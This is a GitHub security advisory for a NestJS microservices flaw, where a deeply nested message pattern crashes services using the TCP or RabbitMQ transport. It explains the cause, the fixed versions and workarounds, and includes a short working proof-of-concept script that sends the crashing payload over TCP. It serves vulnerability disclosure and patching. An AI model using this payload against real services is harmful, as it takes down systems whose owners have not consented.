---
id: "ghsa-m8vh-jmq9-5rjg"
title: "GHSA-m8vh-jmq9-5rjg: Nest: Remote process termination via a deeply nested microservice message pattern"
aliases:
  - "GHSA-m8vh-jmq9-5rjg"
  - "CVE-2026-102281"
order: 79739070
ghsa:
  id: "GHSA-m8vh-jmq9-5rjg"
  severity: "HIGH"
  published: "2026-09-29T23:54:44Z"
  modified: "2026-09-29T23:54:44Z"
  ecosystems:
    - "npm"
  packages:
    - "@nestjs/microservices"
  cwes:
    - "CWE-248"
    - "CWE-674"
---

# GHSA-m8vh-jmq9-5rjg: Nest: Remote process termination via a deeply nested microservice message pattern

| Field | Value |
| --- | --- |
| Advisory | GHSA-m8vh-jmq9-5rjg |
| Aliases | CVE-2026-102281 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-248](https://cwe.mitre.org/data/definitions/248.html), [CWE-674](https://cwe.mitre.org/data/definitions/674.html) |
| Published | 2026-09-29T23:54:44Z |
| Modified | 2026-09-29T23:54:44Z |
| Reviewed by GitHub | 2026-09-29T23:54:44Z |
| Published by NVD | 2026-09-28T22:17:32Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @nestjs/microservices | introduced 0, fixed 11.2.4 |  |
| npm | @nestjs/microservices | introduced 12.0.0, fixed 12.0.2 |  |

## Details

| Field | Value |
| --- | --- |
| Ecosystem | npm |
| Package | `@nestjs/microservices` |
| Affected versions | `>= 12.0.0, < 12.0.2` and `< 11.2.4` |
| Patched versions | `12.0.2` and `11.2.4` (upgrade to `12.0.3` / `11.2.5`) |

##### Summary

A single message whose `pattern` is a deeply nested object terminates a NestJS microservice that uses the TCP or
RabbitMQ transport. The server serialized the client-supplied pattern with `JSON.stringify` to derive the handler
lookup key; on deeply nested input this throws `RangeError: Maximum call stack size exceeded`. The exception escaped
the asynchronous message handler as an unhandled promise rejection, which terminates the Node.js process under the
default `--unhandled-rejections=throw`.

##### Impact

Denial of service, one message per crash, repeatable. The attacker needs to be able to reach the transport: connect
to the TCP transport's port, or publish to the queue or exchange the service consumes from. The TCP transport
performs no authentication by default, so on a reachable port this requires nothing else.

Only the **TCP** and **RabbitMQ** transports are affected. The other transports take the pattern as a string from the
broker topic or channel and never serialize a client-supplied object to build it.

##### Details

In `ServerTCP#handleMessage` and `ServerRMQ#handleMessage` the pattern was stringified without a guard:

```ts
const pattern = isString(packet.pattern)
  ? packet.pattern
  : JSON.stringify(packet.pattern);
```

`JSON.parse` accepts nesting depths that `JSON.stringify` cannot re-serialize, because `JSON.stringify` recurses
natively, so an attacker can craft a payload that parses successfully on arrival and then throws when the pattern is
converted back to a string. Neither transport attached a rejection handler to the promise returned by
`handleMessage`, so the `RangeError` propagated out as an unhandled rejection.

##### Proof of concept

Against a NestJS microservice on the TCP transport (default port 3001). The nested JSON is built as text rather than
with `JSON.stringify`, which is what makes the payload serializable by the attacker but not by the victim:

```js
const { connect } = require('node:net');

const DEPTH = 100_000;
const pattern = '{"nested":'.repeat(DEPTH) + '{}' + '}'.repeat(DEPTH);
const payload = `{"pattern":${pattern},"data":null,"id":"1"}`;

const socket = connect(3001, '127.0.0.1', () => {
  // Nest's TCP framing is <byteLength>#<json>
  socket.write(`${Buffer.byteLength(payload)}#${payload}`);
});
```

The service exits with `RangeError: Maximum call stack size exceeded`. The equivalent payload published to the
consumed queue crashes a RabbitMQ-transport service.

##### Patches

Fixed in **12.0.2** and **11.2.4**.

- Incoming patterns are converted through a guarded `Server#getPatternAsString`, which falls back to a sentinel value
  that matches no handler. Such a message now receives the ordinary "no message handler" response (TCP) or is
  negatively acknowledged (RabbitMQ) instead of crashing the process.
- Rejections escaping `handleMessage` in both transports are routed to `handleError` rather than left unhandled.

##### Workarounds

If you cannot upgrade, restrict network access to the transport so that only trusted peers can reach it. Running the
process with `--unhandled-rejections=warn` prevents the crash but leaves the message unprocessed and is not a
substitute for the fix.

##### Credit

Reported by ZeroVuln Labs.

## References

- WEB: <https://github.com/nestjs/nest/security/advisories/GHSA-m8vh-jmq9-5rjg>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-102281>
- WEB: <https://github.com/nestjs/nest/pull/17737>
- WEB: <https://github.com/nestjs/nest/commit/aa97b5144d8dff1ce700aac521eb86449a679d6f>
- WEB: <https://github.com/nestjs/nest/commit/e9dcd4c7ac64361fbfe79461da85f5b3fc3e02da>
- PACKAGE: <https://github.com/nestjs/nest>
- WEB: <https://github.com/nestjs/nest/releases/tag/v11.2.4>
- WEB: <https://github.com/nestjs/nest/releases/tag/v12.0.2>
